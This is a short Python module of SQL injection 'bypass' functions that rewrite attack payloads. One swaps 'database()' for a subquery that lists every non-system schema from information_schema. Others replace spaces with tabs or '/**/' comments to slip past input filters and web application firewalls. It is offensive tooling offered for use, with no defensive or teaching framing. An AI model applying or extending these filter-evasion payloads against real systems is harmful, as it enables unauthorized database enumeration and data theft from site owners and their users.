import re
def bypass(payload,bypass_func=''):
    if bypass_func != '':
        return globals()[bypass_func](payload)
    bypass_list=[
       "database",
       "space_2",
       ]
    for func in bypass_list:
       if func in globals() and callable(globals()[func]):
            payload=globals()[func](payload)
    return payload

def database(payload):
    db_replace="(SELECT group_concat(schema_name) FROM information_schema.SCHEMATA WHERE schema_name NOT IN('information_schema','mysql','performance_schema','sys'))"
    return payload.replace('database()',db_replace)

def space_1(payload):
    return payload.replace(" ","\t")
 
def space_2(payload):
    return payload.replace(" ","/**/")


# if __name__ == "__main__":
#     for k,v in list(globals().items()):
#         print(k,v)
